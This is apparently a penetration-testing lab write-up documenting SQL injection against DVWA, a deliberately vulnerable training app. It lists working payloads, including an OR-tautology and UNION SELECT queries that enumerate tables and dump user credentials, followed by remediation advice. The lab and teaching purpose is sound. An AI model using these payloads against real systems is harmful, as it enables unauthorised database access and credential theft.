# Web Testing 1 — SQL Injection on DVWA

## Vulnerability Details
| Field | Details |
|-------|---------|
| CWE | CWE-89 (SQL Injection) |
| CVSS Score | 8.8 (High) |
| URL | http://192.168.137.132/dvwa/vulnerabilities/sqli/ |
| Parameter | id (GET) |
| Tool | Burp Suite |

## Background
DVWA's SQL injection page passes the `id` GET parameter directly into a MySQL query without parameterisation. User input becomes part of the query, allowing full database extraction.

## Testing Steps

### Step 1 — Confirm injection point
```
Input: '
Result: MySQL syntax error displayed — confirms injection and verbose error disclosure
```

### Step 2 — Extract all users
```
Input: 1' OR '1'='1
Result: All user records returned
```

### Step 3 — UNION-based extraction
```
# Determine column count
1' UNION SELECT null, null-- -

# Extract database version
1' UNION SELECT null, version()-- -

# Extract database name
1' UNION SELECT null, database()-- -

# Extract table names
1' UNION SELECT null, table_name FROM information_schema.tables WHERE table_schema=database()-- -

# Dump credentials
1' UNION SELECT user, password FROM users-- -
```

## Evidence
- SQL syntax error confirmed injection point
- MySQL version extracted via UNION attack
- Password hashes dumped from users table

## Remediation
- Use parameterised queries / prepared statements
- Implement strict input validation
- Disable verbose database error messages in production
- Apply principle of least privilege to database accounts
